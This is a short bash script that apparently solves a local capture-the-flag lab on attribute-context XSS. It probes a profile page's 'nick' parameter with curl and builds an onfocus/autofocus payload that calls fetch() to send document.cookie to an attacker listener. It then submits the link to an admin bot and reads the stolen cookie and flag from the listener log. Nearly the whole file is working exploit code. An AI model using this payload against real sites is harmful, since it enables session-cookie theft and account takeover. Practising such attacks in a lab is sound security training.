#!/usr/bin/env bash
# 10 XSS (attribute context) from a Kali terminal: probe which characters survive with curl, build the payload,
# URL-encode it with jq, send the link to the admin bot, read the stolen cookie from our listener's log.
# (On Kali the listener is usually `python3 -m http.server 8000` or `nc -lvnp 8000`; the lab uses its attacker box on :5001.)
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null
curl -s -G $T/xss/profile --data-urlencode "nick=zq1<>\"'\`" | grep -o 'value="zq1[^>]*' | head -1
payload="\" autofocus onfocus=\"fetch('$A/collect?c='+encodeURIComponent(document.cookie))\" x=\""
enc=$(jq -rn --arg p "$payload" '$p|@uri')
curl -s -G $T/bot/visit --data-urlencode demo=10 --data-urlencode "url=$T/xss/profile?nick=$enc" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w10
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w10 | head -1)"
